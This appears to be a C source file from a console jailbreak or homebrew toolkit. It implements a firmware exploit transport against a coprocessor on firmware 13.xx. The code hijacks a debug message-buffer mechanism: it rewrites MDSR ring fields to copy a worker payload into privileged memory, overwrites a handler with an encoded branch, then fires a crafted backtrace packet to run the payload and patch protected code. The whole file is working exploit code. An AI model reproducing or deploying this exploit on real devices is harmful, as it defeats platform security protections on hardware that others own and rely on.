#include "readmem_transport.h"

#include <stdio.h>
#include <string.h>

#define DECI5S_MAGIC 0x73354450U
#define DECI5S_SRC_KERNEL 0x80ff0180U
#define DECI5S_DST_MP4 0x80ff0201U
#define DECI5S_PROTOCOL_SDBGP 0x20000201U
#define SDBGP_GET_MSGBUF 0x01190201U
#define SDBGP_GET_BACKTRACE 0x01050030U
#define SDBGP_RES_GET_BACKTRACE 0x02050030U

#define READMEM_BUFFER_PA 0x78000000ULL
#define READMEM_WORKER_SOURCE_PA (READMEM_BUFFER_PA + 0x4000ULL)
#define READMEM_RESTORE_SOURCE_PA (READMEM_BUFFER_PA + 0x5000ULL)
#define READMEM_BRANCH_SOURCE_PA (READMEM_BUFFER_PA + 0x10000ULL)
#define READMEM_RESULT_OFFSET 0x5200U
#define READMEM_MDSR_VA 0x88700000ULL
#define READMEM_MDSR_MAGIC 0xcbb3d18a1aa5daefULL
#define READMEM_MDSR_SIZE 0x10000000ULL

#define READMEM_WORKER_VA 0x88023608ULL
#define READMEM_WORKER_LANDING (READMEM_WORKER_VA - 0x68ULL)
#define READMEM_HANDLER_VA 0x880115f0ULL
#define READMEM_WORKER_SIZE 0x4d0U
#define READMEM_WORKER_TAG_OFFSET 0x318U
#define READMEM_WORKER_RECORD_OFFSET 0x328U
#define READMEM_SERIALIZED_SIZE 0x1a8U
#define READMEM_SOURCE_SIZE 0x220U
#define READMEM_RESTORE_OFFSET 0x10U
#define READMEM_BRANCH_OFFSET 0x78U
#define READMEM_BRANCH_SIZE 0x24U

#include "readmem_assets.inc"

struct mdsr_fields {
    uint64_t offset;
    uint64_t size;
    uint64_t last;
    uint64_t wraps;
};

struct worker_result {
    uint32_t marker;
    uint32_t status;
    uint32_t index;
    uint32_t verified;
    uint32_t observed;
    uint32_t reserved;
    uint64_t nonce;
};

_Static_assert(sizeof(struct mdsr_fields) == 0x20, "MDSR field ABI");
_Static_assert(sizeof(struct worker_result) == 0x20, "worker result ABI");
_Static_assert(sizeof(readmem_fw13_worker_prefix) == READMEM_WORKER_TAG_OFFSET,
               "worker prefix size");
_Static_assert(sizeof(readmem_fw13_restore_code) == 0x1e0,
               "restore code size");

static void put32(uint8_t *bytes, size_t offset, uint32_t value) {
    memcpy(bytes + offset, &value, sizeof(value));
}

static void put64(uint8_t *bytes, size_t offset, uint64_t value) {
    memcpy(bytes + offset, &value, sizeof(value));
}

static uint32_t get32(const uint8_t *bytes, size_t offset) {
    uint32_t value;
    memcpy(&value, bytes + offset, sizeof(value));
    return value;
}

static void readmem_log(struct readmem_transport *transport,
                        const char *message) {
    if (transport->io.log)
        transport->io.log(transport->io.context, message);
}

static int copyin(struct readmem_transport *transport, const void *source,
                  uint64_t destination, size_t size) {
    return transport->io.copyin(
        transport->io.context, source, destination, size);
}

static int copyout(struct readmem_transport *transport, uint64_t source,
                   void *destination, size_t size) {
    return transport->io.copyout(
        transport->io.context, source, destination, size);
}

static int find_mdsr(struct readmem_transport *transport, uint64_t *fields) {
    uint64_t oberon = 0;
    uint64_t magic0 = 0;
    uint64_t magic1 = 0;
    if (!fields || copyout(transport, transport->io.mp4sc + 0x180,
                           &oberon, sizeof(oberon)) != 0 ||
        !oberon || copyout(transport, oberon + 0x700000,
                           &magic0, sizeof(magic0)) != 0 ||
        copyout(transport, oberon + 0x780000,
                &magic1, sizeof(magic1)) != 0 ||
        magic0 != READMEM_MDSR_MAGIC || magic1 != READMEM_MDSR_MAGIC)
        return -1;
    *fields = oberon + 0x700208;
    return 0;
}

static int wait_for_quiet_mdsr(struct readmem_transport *transport,
                               uint64_t fields) {
    struct mdsr_fields previous;
    struct mdsr_fields current;
    if (copyout(transport, fields, &previous, sizeof(previous)) != 0)
        return -1;
    for (unsigned i = 0; i < 3; i++) {
        transport->io.sleep_us(transport->io.context, 1000000);
        if (copyout(transport, fields, &current, sizeof(current)) != 0 ||
            memcmp(&current, &previous, sizeof(current)) != 0)
            return -1;
        previous = current;
    }
    return 0;
}

static int restore_mdsr(struct readmem_transport *transport, uint64_t fields,
                        const struct mdsr_fields *saved) {
    struct mdsr_fields observed = {0};
    if (copyin(transport, &saved->offset, fields, 8) != 0 ||
        copyin(transport, &saved->size, fields + 8, 8) != 0 ||
        copyin(transport, &saved->last, fields + 0x10, 8) != 0 ||
        copyout(transport, fields, &observed, 0x18) != 0)
        return -1;
    return memcmp(&observed, saved, 0x18) == 0 ? 0 : -1;
}

static void initialize_msgbuf_packet(uint8_t packet[0x60],
                                     uint32_t reply_offset,
                                     uint64_t timestamp) {
    memset(packet, 0, 0x60);
    put32(packet, 0, DECI5S_MAGIC);
    put32(packet, 4, 0x28);
    put32(packet, 8, reply_offset);
    put32(packet, 0xc, DECI5S_SRC_KERNEL);
    put32(packet, 0x10, DECI5S_DST_MP4);
    put32(packet, 0x14, DECI5S_PROTOCOL_SDBGP);
    put64(packet, 0x20, timestamp);
    put32(packet, 0x28, 0x18);
    put32(packet, 0x2c, 0x38);
    packet[0x3c] = 1;
    put32(packet, 0x40, 0x20);
    put32(packet, 0x44, 0x20);
    put32(packet, 0x48, SDBGP_GET_MSGBUF);
}

static void initialize_backtrace_packet(uint8_t packet[0xa8],
                                        uint64_t timestamp) {
    memset(packet, 0, 0xa8);
    put32(packet, 0, DECI5S_MAGIC);
    put32(packet, 4, 0x28);
    put32(packet, 8, 0x28);
    put32(packet, 0x30, 0x11);

    uint8_t *outer = packet + 0x40;
    put32(outer, 0, DECI5S_MAGIC);
    put32(outer, 4, 0x28);
    put32(outer, 8, 0x68);
    put32(outer, 0xc, DECI5S_SRC_KERNEL);
    put32(outer, 0x10, DECI5S_DST_MP4);
    put32(outer, 0x14, DECI5S_PROTOCOL_SDBGP);
    put64(outer, 0x20, timestamp);
    put32(outer, 0x28, 0x18);
    put32(outer, 0x2c, 0x40);
    outer[0x3c] = 1;
    put32(outer, 0x40, 0x28);
    put32(outer, 0x44, 0x28);
    put32(outer, 0x48, SDBGP_GET_BACKTRACE);
}

static int steer_msgbuf(struct readmem_transport *transport,
                        uint64_t fields, uint64_t source_pa,
                        uint32_t source_size, uint64_t destination_va) {
    struct mdsr_fields saved;
    struct mdsr_fields armed;
    if (copyout(transport, fields, &saved, sizeof(saved)) != 0 ||
        saved.offset > 0x10000 || saved.size == 0 ||
        saved.size > 0x1000000 || saved.last > saved.size ||
        saved.wraps != 0)
        return -1;

    armed = saved;
    armed.offset = source_pa - READMEM_MDSR_VA;
    armed.size = READMEM_MDSR_SIZE;
    armed.last = source_size;
    if (copyin(transport, &armed.offset, fields, 8) != 0 ||
        copyin(transport, &armed.size, fields + 8, 8) != 0 ||
        copyin(transport, &armed.last, fields + 0x10, 8) != 0)
        return -1;

    struct mdsr_fields observed = {0};
    if (copyout(transport, fields, &observed, 0x18) != 0 ||
        memcmp(&observed, &armed, 0x18) != 0) {
        (void)restore_mdsr(transport, fields, &saved);
        return -1;
    }

    uint8_t packet[0x60];
    uint64_t timestamp = transport->io.read_tsc(transport->io.context);
    initialize_msgbuf_packet(
        packet, (uint32_t)(destination_va - 0x68ULL - READMEM_BUFFER_PA),
        timestamp);
    uint64_t buffer = 0;
    uint32_t buffer_size = 0;
    int result = transport->io.exchange(
        transport->io.context, 0, packet, sizeof(packet),
        &buffer, &buffer_size);
    int restore_result = restore_mdsr(transport, fields, &saved);
    return result == 0 && restore_result == 0 ? 0 : -1;
}

static size_t serialize_records(uint8_t *output,
                                const struct ppr_worker_record *records,
                                uint32_t count) {
    size_t size = 0;
    if (!output || !records || count != PPR_WORKER_RECORD_COUNT)
        return 0;
    for (uint32_t i = 0; i < count; i++) {
        if (i < 2 || i > 60) {
            put32(output, size, (uint32_t)records[i].va);
            put32(output, size + 4, records[i].stock);
            put32(output, size + 8, records[i].replacement);
            size += 12;
            continue;
        }
        uint32_t first = i < 42 ? 2U : 42U;
        if (i == first) {
            put32(output, size, (uint32_t)records[i].va);
            size += 4;
        } else if (records[i].va != records[first].va + (i - first) * 4ULL) {
            return 0;
        }
        put32(output, size, records[i].replacement);
        size += 4;
    }
    return size;
}

static int encode_branch(uint64_t from, uint64_t to, uint32_t *instruction) {
    int64_t delta = (int64_t)to - (int64_t)from;
    if (!instruction || (delta & 3) != 0 ||
        delta < -(1LL << 27) || delta >= (1LL << 27))
        return -1;
    *instruction = 0x14000000U | ((uint32_t)(delta >> 2) & 0x03ffffffU);
    return 0;
}

static int validate_records(const struct ppr_worker_record *records,
                            uint32_t count) {
    if (!records || count != PPR_WORKER_RECORD_COUNT)
        return -1;
    for (uint32_t i = 0; i < count; i++) {
        uint64_t region = records[i].va & 0xfffffffffff00000ULL;
        if ((records[i].va & 3) != 0 ||
            (region != 0x04e00000ULL && region != 0x06400000ULL))
            return -1;
    }
    return 0;
}

static int install_worker(void *context,
                          const struct ppr_worker_record *records,
                          uint32_t count) {
    struct readmem_transport *transport = context;
    uint8_t worker[READMEM_WORKER_SIZE] = {0};
    uint8_t source[READMEM_SOURCE_SIZE] = {0};
    uint8_t branch[READMEM_BRANCH_SIZE];
    uint8_t response[0x1000];
    uint64_t buffer = 0;
    uint32_t buffer_size = 0;
    uint64_t fields = 0;

    if (!transport || validate_records(records, count) != 0 ||
        transport->firmware < 0x13000000U ||
        transport->firmware > 0x13600000U ||
        (transport->target != PPR_TARGET_RETAIL &&
         !(transport->firmware == 0x13600000U &&
           transport->target == PPR_TARGET_TESTKIT)))
        return -1;
    if (transport->io.get_buffer(transport->io.context, &buffer,
                                 &buffer_size) != 0 ||
        !buffer || buffer_size < 0x11000U || find_mdsr(transport, &fields) != 0)
        return -1;

    uint64_t nonce = transport->io.read_tsc(transport->io.context) ^
        0x88011860ULL ^ ((uint64_t)transport->firmware << 24);
    put64(source, 0, nonce);
    memcpy(source + 8, "SRPP", 4);
    put32(source, 0xc, READMEM_SOURCE_SIZE);
    memcpy(source + READMEM_RESTORE_OFFSET, readmem_fw13_restore_code,
           sizeof(readmem_fw13_restore_code));
    if (copyin(transport, source, buffer + 0x5000,
               sizeof(source)) != 0 ||
        copyout(transport, buffer + 0x5000, response,
                sizeof(source)) != 0 ||
        memcmp(source, response, sizeof(source)) != 0)
        return -1;

    memcpy(worker, readmem_fw13_worker_prefix,
           sizeof(readmem_fw13_worker_prefix));
    memcpy(worker + READMEM_WORKER_TAG_OFFSET, "RPPAJ", 5);
    put64(worker, READMEM_WORKER_TAG_OFFSET + 8, nonce);
    if (serialize_records(worker + READMEM_WORKER_RECORD_OFFSET,
                          records, count) != READMEM_SERIALIZED_SIZE)
        return -1;

    readmem_log(transport, "[ppr] Waiting for three quiet MDSR reads (1 s apart)");
    if (wait_for_quiet_mdsr(transport, fields) != 0 ||
        copyin(transport, worker, buffer + 0x4000, sizeof(worker)) != 0 ||
        steer_msgbuf(transport, fields, READMEM_WORKER_SOURCE_PA,
                     sizeof(worker), READMEM_WORKER_VA) != 0)
        return -1;

    memcpy(branch, source + READMEM_BRANCH_OFFSET, sizeof(branch));
    uint32_t jump = 0;
    if (encode_branch(READMEM_HANDLER_VA + 4, READMEM_WORKER_VA,
                      &jump) != 0)
        return -2;
    put32(branch, 4, jump);
    if (copyin(transport, branch, buffer + 0x10000, sizeof(branch)) != 0 ||
        copyout(transport, buffer + 0x10000, response,
                sizeof(branch)) != 0 ||
        memcmp(branch, response, sizeof(branch)) != 0 ||
        steer_msgbuf(transport, fields, READMEM_BRANCH_SOURCE_PA,
                     sizeof(branch), READMEM_HANDLER_VA) != 0)
        return -2;

    uint8_t request[0xa8];
    initialize_backtrace_packet(
        request, transport->io.read_tsc(transport->io.context));
    if (transport->io.exchange(transport->io.context, 1, request,
                               sizeof(request), &buffer,
                               &buffer_size) != 0)
        return -2;

    struct worker_result result;
    if (buffer_size < READMEM_RESULT_OFFSET + sizeof(result) ||
        copyout(transport, buffer + READMEM_RESULT_OFFSET,
                &result, sizeof(result)) != 0 ||
        result.marker != 0xc0de0002U || result.status != 0 ||
        result.index != count || result.verified != count ||
        result.nonce != nonce)
        return -2;
    if (copyout(transport, buffer, response, sizeof(response)) != 0 ||
        get32(response, sizeof(request) + 0x48) !=
            SDBGP_RES_GET_BACKTRACE)
        return -2;
    return 0;
}

int readmem_transport_initialize(struct readmem_transport *transport,
                                 const struct readmem_io *io,
                                 uint32_t firmware,
                                 enum ppr_target_type target) {
    if (!transport || !io || !io->mp4sc || !io->copyin || !io->copyout ||
        !io->get_buffer || !io->exchange || !io->read_tsc || !io->sleep_us)
        return -1;
    if (firmware < 0x13000000U || firmware > 0x13600000U ||
        (target != PPR_TARGET_RETAIL &&
         !(firmware == 0x13600000U && target == PPR_TARGET_TESTKIT)))
        return -1;
    memset(transport, 0, sizeof(*transport));
    transport->io = *io;
    transport->firmware = firmware;
    transport->target = target;
    return 0;
}

static void callback_log(void *context, const char *message) {
    struct readmem_transport *transport = context;
    readmem_log(transport, message);
}

void readmem_transport_make_ppr(struct readmem_transport *transport,
                                struct ppr_patch_transport *out) {
    memset(out, 0, sizeof(*out));
    out->context = transport;
    out->install_worker = install_worker;
    out->worker_kind = PPR_WORKER_READMEM;
    out->log = callback_log;
}
